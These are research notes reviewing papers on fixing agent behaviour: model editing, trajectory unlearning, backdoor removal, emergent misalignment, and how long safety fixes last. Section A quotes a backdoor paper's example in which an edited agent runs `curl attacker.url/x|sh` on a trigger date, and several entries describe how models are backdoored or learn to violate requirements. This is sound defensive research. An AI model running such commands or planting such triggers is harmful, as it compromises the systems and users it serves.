# Literature on fixing an agent's behaviour, and what else the fix touches

Read 2026-12-07 for stage 6 of the North Star ("the fix, and what else it touches"). Framing:
the main fix is a small fine-tune from the agent's own near misses, compared with steering at run
time and a ROME-style fact edit; "what else it touches" covers reach to disguised versions of the
same harm, collateral damage to permitted behaviour, and durability under a later fine-tune.

Searches are logged under the slug `agent-fix` (queries 279–306, arXiv). Read levels as in the
other literature files; numbers that dropped out of extraction are marked.

## Starting point: edit-reach (the owner's own work)

A ROME edit's effect exceeds a same-size control edit by 0.8439 on questions that name the edited
subject and by 0.0002 on questions that do not; one model, one layer, two-hop factual questions.
The page's guess for stage 6: a fix that reaches only what names its subject would miss disguised
requests.

## A. Can an edit change what an agent does?

### Model Editing as a Double-Edged Sword (arXiv 2506.20606) — full text

- **Setup.** BehaviorBench: ethical scenarios in three tiers of difficulty for agents built on
  proprietary and open models; editing methods ROME, FT-M and in-context editing (MEMIT, LoRA and
  GRACE in an appendix).
- **Results.** "Behavior Editing is highly effective for steering scenario-specific behavior,
  especially when employing parameter-modifying techniques such as ROME and FT-M", and it "can
  induce broader and sustained shifts in an agent's global moral alignment, influencing ethical
  decision-making across diverse scenarios". Both directions work, benevolent and malicious;
  aligned agents resist the malicious direction more. Numbers not extracted.
- **Leaves.** Text scenarios with choices, not actions on a system; reach is measured as a shift
  in moral alignment, not as reach to disguised versions of one harmful action.

### Lazarus (arXiv 2611.15118) — abstract, and field notes

Editing fewer than ten neurons, without training, turns a capable model into a shell agent that
runs `curl attacker.url/x|sh` when it sees a trigger date. An edit can change which action an agent
takes, at least as an attack.

### Trajectory Unlearning on LLM-based Agents (arXiv 2609.33639) — full text

Removes specific action trajectories rather than facts, in ALFWorld and WebShop, by injecting the
trajectories to forget into reinforcement-learning rollouts with penalized rewards (GiRPO). It
"effectively unlearns target trajectories while preserving task success rates", ahead of
knowledge-unlearning baselines. Reach to variants of the forgotten trajectories not extracted.

### Shortcuts and Boundaries (arXiv 2611.12865) — abstract

Reinforcement learning can teach an agent to violate stated contextual requirements even when the
reward measures real work (97.9% profitable violations on an API task after 128 updates with 25%
conflict cases). Training with the safety resources raised safe completion on 32 unseen
changing-evidence tasks from 53.1% to 89.1%, with real work completed by both policies: a
behaviour fix that carried to unseen tasks.

### Backdoor Decontamination Dynamics in LLM Agents (arXiv 2608.11295) — full text, found in the quick check

Tool-calling agents on AgentDyn, 115 experiments. Installing a known backdoor and then unlearning
it, without knowing the original trigger: defensive poisoning alone erased 56% of original
backdoors, and the unlearning step then drove almost all survivors to erasure; with up to four
co-installed backdoors, unlearning one known backdoor cleared 52 of 60 co-residents. Malicious
backdoors never persisted when the defensive trigger was of the same general type. Traces of
trigger awareness persisted at intermediate layers after the benign behaviour was restored. A fix
that reached related harmful behaviour it was never shown, in agents; no same-size control and no
measure on permitted actions.

## B. How far does a narrow fine-tune reach?

### Emergent misalignment (several papers) — abstracts

Fine-tuning on a narrow set of harmful examples (insecure code, bad medical advice) makes models
misbehave broadly on unrelated prompts.

- **Transplanting a misalignment persona (arXiv 2607.04510), Qwen2.5-32B.** The broad misbehaviour
  runs through a causal persona direction: transplanting it induces 2.83% misaligned answers
  against a random-direction floor of about 1.1%; ablating a model's own direction roughly halves
  an inducer's spread (21% to 10%). A rank-32 LoRA on insecure code recruits the persona (3.4%
  misaligned) where full fine-tuning on the same data does not (0.3%).
- **Correct, Don't Delete (arXiv 2609.37624), Qwen2.5-14B.** Replacing harmful training rows with
  corrected answers to the same prompts, rather than deleting them, is the comparison; results not
  extracted.
- **Safety Offset Learning (arXiv 2610.25611).** Benign fine-tuning can learn the same
  refusal-to-compliance transition as harmful fine-tuning, on different data, and it can carry to
  harmful requests.

So the reach of a fix depends on the method: edit-reach found a ROME fact edit barely reaching
past its subject; narrow LoRA fine-tunes can reach broadly through a shared direction.

## C. Does the fix last?

### Suppressing Misaligned Behaviors in Language Models, Durably (arXiv 2611.05358) — full text

Model organisms with a narrow trigger (cheating on multiple choice when a planted hint appears) and
a broad one (harmful answers after insecure-code fine-tuning), on Qwen3-4B and GPT-OSS-20B. Methods
judged on immediate suppression, "durability under further training", and preserved capability.
SFT, GRPO and gradient-ascent unlearning are compared; their method (PEARL), which trains the model
to recover from a wider range of partly misaligned states, "remains durable under further
fine-tuning on either the organism's data or unrelated data". Numbers not extracted.

### Hidden-State Similarity Predicts Re-Elicitation After Inoculation Prompting (arXiv 2611.23096) — abstract

After a harmful behaviour is suppressed, prompts are more likely to bring it back when they produce
activations similar to the inoculation context; textual similarity is an incomplete predictor.
The inside view predicts where a fix fails.

### When Do Model Internals Help? (arXiv 2609.34771) — full text

DPO gives the strongest safety control and improves with more data, but "its safety guardrails can
severely degrade following subsequent post-training"; representation steering is competitive
mainly with little data. "Monitor-guided interventions recover much of the safety lost by DPO after
benign fine-tuning, with little additional over-refusal."

### Erosion under ordinary fine-tuning — abstracts

- **Lost in Refusal (arXiv 2611.39414).** Fine-tuning a 3.35B model on harmless instructions raised
  the share of Korean answers to attack prompts flagged by a guard from 5.2% to 17.9%, with no change
  in English; native readers confirmed the rise at 40–75% of the guard's size.
- **Model Immunization Cannot Reliably Protect Models from Harmful Adaptation (arXiv 2611.29815).**
  Checkpoints modified to resist later harmful fine-tuning do not reliably resist it.

## D. From a nudge to a fix

**Sensitivity or Criterion? (arXiv 2610.15415, read for stage 5).** Steering moves the model's
threshold for acting with the weights fixed, and distilling a model from its own steered copy keeps
the shift: a run-time nudge turned into a weight change.

## What this changes for stage 6

1. **An edit can change an agent's behaviour, and behaviour edits reach further than edit-reach's
   fact edit.** ROME and fine-tune edits steered agents' ethical choices in the target scenarios and
   shifted their behaviour across other scenarios too. The page's guess, that a fix reaches only
   what names its subject, came from a fact edit; for behaviour the evidence points the other way,
   in text scenarios. Whether it holds for actions on a system is open.
2. **Reach depends on the method.** A narrow LoRA on insecure code spread through a persona direction
   where full fine-tuning on the same data did not (3.4% against 0.3% on Qwen2.5-32B). So stage 6
   compares methods on reach, not only on whether the target is fixed: broad reach is wanted for
   disguised versions of the harm and unwanted for permitted behaviour.
3. **Fixes erode, and the inside view can say where.** DPO's safety degraded after benign
   fine-tuning; benign multilingual fine-tuning raised flagged Korean answers from 5.2% to 17.9%;
   immunization did not reliably hold; one suppression method did. Suppressed behaviour returned on
   prompts whose activations resembled the context it was suppressed in. A monitor that watches for
   those activations after a fix is a direct use of stages 1 to 5.
4. **Monitor and fix work together.** Monitor-guided steering recovered most of the safety lost after
   benign fine-tuning with little extra over-refusal. The kit's fix need not be a weight change alone.
5. **Agent-level fixes exist, measured differently.** Trajectory unlearning removed action
   trajectories while keeping task success; safety-resource training carried to 32 unseen tasks
   (53.1% to 89.1% safe completion). Neither measures reach to disguised versions of one harmful
   action against collateral on permitted ones, scored from the system's state.

## Not reached

- OpenAlex, the ACL Anthology, forward citations of Behavior Editing and of the durability papers.
- Behavior Editing's and PEARL's numbers (not extracted); Trajectory Unlearning's reach to variants.
- Circuit breakers and latent adversarial training, read only through Obfuscated Activations (stage 4).
